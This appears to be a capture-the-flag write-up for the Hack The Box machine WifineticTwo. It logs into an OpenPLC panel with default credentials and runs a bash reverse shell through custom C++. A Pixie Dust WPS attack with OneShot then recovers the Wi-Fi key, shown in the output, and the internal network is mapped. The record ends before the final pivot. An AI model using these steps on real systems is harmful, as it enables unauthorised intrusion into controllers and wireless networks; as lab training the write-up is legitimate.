---
name: Wifinetictwo
difficulty: Medium
os: Linux
thumbnail: https://labs.hackthebox.com/storage/avatars/16c5889acc1ca177c6b343c76bebcdaf.png
active: false
summary: Default OpenPLC credentials give a shell, and a WPS attack gets onto the router's Wi-Fi.
---

WifineticTwo is a Medium Linux box with a wireless twist. An OpenPLC panel with default credentials runs attacker-supplied C++ for the first shell. From there the host can see a WPS-enabled access point, and a Pixie Dust attack recovers its WPA key; connecting to that network puts you on the internal segment with the router as the final target.

# OpenPLC Panel

Port 80 serves an OpenPLC login panel at http://wifinetictwo.htb/login.

After poking at it, the credentials turn out to be the defaults: `openplc` / `openplc`.

OpenPLC's hardware page compiles custom C++ for the PLC runtime, which runs as root. Overwriting `initCustomLayer()` with a reverse shell is enough:

```cpp
#include <iostream>
#include <cstdlib>

void initCustomLayer()
{
  system("bash -c 'bash -i -p >& /dev/tcp/10.10.15.64/4444 0>&1'");
}
```

Upgrade shell:

```sh
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

This host has a `wlan0` interface, which is unusual for a server. Scan for nearby networks:

```sh
iw wlan0 scan
```

```
BSS 02:00:00:00:01:00(on wlan0)
        last seen: 6049.900s [boottime]
        TSF: 1712539269369544 usec (19821d, 01:21:09)
        freq: 2412
        beacon interval: 100 TUs
        capability: ESS Privacy ShortSlotTime (0x0411)
        signal: -30.00 dBm
        last seen: 0 ms ago
        Information elements from Probe Response frame:
        SSID: plcrouter
        Supported rates: 1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0
        DS Parameter set: channel 1
        ERP: Barker_Preamble_Mode
        Extended supported rates: 24.0 36.0 48.0 54.0
        RSN:     * Version: 1
                 * Group cipher: CCMP
                 * Pairwise ciphers: CCMP
                 * Authentication suites: PSK
                 * Capabilities: 1-PTKSA-RC 1-GTKSA-RC (0x0000)
        Supported operating classes:
                 * current operating class: 81
        Extended capabilities:
                 * Extended Channel Switching
                 * SSID List
                 * Operating Mode Notification
        WPS:     * Version: 1.0
                 * Wi-Fi Protected Setup State: 2 (Configured)
                 * Response Type: 3 (AP)
                 * UUID: 572cf82f-c957-5653-9b16-b5cfb298abf1
                 * Manufacturer:
                 * Model:
                 * Model Number:
                 * Serial Number:
                 * Primary Device Type: 0-00000000-0
                 * Device name:
                 * Config methods: Label, Display, Keypad
                 * Version2: 2.0
```

# WPS Attack

The access point has WPS enabled (see the `WPS` block above). This article is good background on the weakness: [https://firewalltimes.com/wps-attacks/](https://firewalltimes.com/wps-attacks/)

The technique that fits is the Pixie Dust attack, which recovers the WPS PIN offline. Reaver wouldn't cooperate with its dependencies here, so I used OneShot instead: [https://github.com/kimocoder/OneShot](https://github.com/kimocoder/OneShot)

Bundle `pixiewps` and OneShot together, transfer the archive onto the box, and run it:

```sh
python3 oneshot.py -i wlan0 -K
```

```
python3 oneshot.py -i wlan0 -K
[*] Running wpa_supplicant…
[*] BSSID not specified (--bssid) — scanning for available networks
Network marks: Possibly vulnerable | WPS locked | Already stored
Networks list:
#    BSSID              ESSID                     Sec.     PWR  WSC device name             WSC model
1)   02:00:00:00:01:00  plcrouter                 WPA2     -30
Select target (press Enter to refresh): 1
[*] Running wpa_supplicant…
[*] Trying PIN '12345670'…
[*] Scanning…
[*] Authenticating…
[+] Authenticated
[*] Associating with AP…
[+] Associated with 02:00:00:00:01:00 (ESSID: plcrouter)
[*] Received Identity Request
[*] Sending Identity Response…
[*] Received WPS Message M1
[P] E-Nonce: AD7FD051CA970C81DA4CA64B97798309
[*] Sending WPS Message M2…
[P] PKR: 6C3F960B766545A4DB8777A06DCDFD6B8FD2A308E72E5507BC1A471EEACE09FF7C5D5D7197D628CAA341E557D7560D3E5B2C0ACC6B2323916E5525227B32FF3495F48609658F9A35650133C670B40B2C4F1472EAFDA3E682F05199546360FDFB9C6A566789BB23AD92F39D55DCB9F1F2FBE06F8FE93BAD0D0C6485E44CA7AEAEF3665FB3960E5BC0449658E8B1C40DE780634C8A8B14E9D6DCBB67B60ED7663C0F63186A321DC8ECD1297E1C0F67AEBDCCA23004C0523E4BDDEA33085F8AFF54
[P] PKE: F20C6E5F09EFB0033E73D3F5965110A04666513E20CEF7FC2FEB63C505AC22A5FAFC5E3DB116DBF2880BD8866DD2004D977E87A0E0644C592B83D23DCEA98CE1CB75518FA7587E9D4CF11ABB057893A7FED41A0FE4AAE6C9CB0002ACE2A5C7C6BFD19BA76707B68843C1898F6664183327D1C4CAE3BBB2C806F592F9327B1AC4002A7605568457CD895A36A0E6C01DAC9BCDD98EE13ECD39946C5ABCA22F1B3183E1E2D6B2E3F39F81389F3692124CCB7636E63D437B875C089DC2CF6704AADC
[P] AuthKey: 750836DAF3EC36D74A708988BCF5D5D5F1EFE0DEE82559FBC79C911F87F86EBD
[*] Received WPS Message M3
[P] E-Hash1: 0ADA08A68627777CE80CD0FE82E00C83821215AD24E14DA168C2AA83AD95BC82
[P] E-Hash2: 7E3F4DE4CB11D1D3CA35459EF3F8E7D42C6346B1AE6A32FB6597AD91BF279843
[*] Sending WPS Message M4…
[*] Received WPS Message M5
[+] The first half of the PIN is valid
[*] Sending WPS Message M6…
[*] Received WPS Message M7
[+] WPS PIN: '12345670'
[+] WPA PSK: 'NoWWEDoKnowWhaTisReal123!'
[+] AP SSID: 'plcrouter'
[+]
```

With the PSK recovered, connect to `plcrouter`. This guide covers the systemd and wpa_supplicant setup: [https://wiki.somlabs.com/index.php/Connecting_to_WiFi_network_using_systemd_and_wpa-supplicant](https://wiki.somlabs.com/index.php/Connecting_to_WiFi_network_using_systemd_and_wpa-supplicant)

```sh
curl http://10.10.15.64:8000/wifinetictwo/wpa_supplicant.conf >> /etc/wpa_supplicant/wpa_supplicant-wlan0.conf
curl http://10.10.15.64:8000/wifinetictwo/25-wlan.network >> /etc/systemd/network/25-wlan.network
systemctl enable wpa_supplicant@wlan0.service
systemctl restart systemd-networkd.service
systemctl restart wpa_supplicant@wlan0.service
```

Now on the wireless network, sweep it for live hosts:

```sh
for i in {1..254} ;do (ping -c 1 10.0.3.$i | grep "bytes from" &) ;done
```

```
64 bytes from 10.0.3.1: icmp_seq=1 ttl=64 time=0.055 ms
64 bytes from 10.0.3.2: icmp_seq=1 ttl=64 time=0.015 ms
64 bytes from 10.0.3.3: icmp_seq=1 ttl=64 time=0.155 ms
64 bytes from 10.0.3.5: icmp_seq=1 ttl=64 time=0.076 ms
64 bytes from 10.0.3.4: icmp_seq=1 ttl=64 time=0.090 ms
64 bytes from 10.0.3.6: icmp_seq=1 ttl=64 time=0.096 ms
64 bytes from 10.0.3.7: icmp_seq=1 ttl=64 time=0.091 ms
64 bytes from 10.0.3.8: icmp_seq=1 ttl=64 time=0.061 ms
64 bytes from 10.0.3.9: icmp_seq=1 ttl=64 time=0.093 ms
64 bytes from 10.0.3.10: icmp_seq=1 ttl=64 time=0.073 ms
64 bytes from 10.0.3.11: icmp_seq=1 ttl=64 time=0.068 ms
64 bytes from 10.0.3.18: icmp_seq=1 ttl=64 time=0.079 ms
64 bytes from 10.0.3.44: icmp_seq=1 ttl=64 time=0.065 ms
64 bytes from 10.0.3.52: icmp_seq=1 ttl=64 time=0.014 ms
64 bytes from 10.0.3.78: icmp_seq=1 ttl=64 time=0.067 ms
64 bytes from 10.0.3.83: icmp_seq=1 ttl=64 time=0.066 ms
64 bytes from 10.0.3.152: icmp_seq=1 ttl=64 time=0.077 ms
64 bytes from 10.0.3.197: icmp_seq=1 ttl=64 time=0.069 ms
64 bytes from 10.0.3.237: icmp_seq=1 ttl=64 time=0.078 ms
64 bytes from 10.0.3.234: icmp_seq=1 ttl=64 time=0.068 ms
```

```
Nmap scan report for 10.0.3.1
Host is up (0.000017s latency).
Not shown: 1153 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
53/tcp   open  domain
8080/tcp open  http-alt
MAC Address: 00:16:3E:00:00:00 (Unknown)
```

The gateway at `10.0.3.1` is the access point itself, and it has SSH open. Pivoting onto it is the path to root.
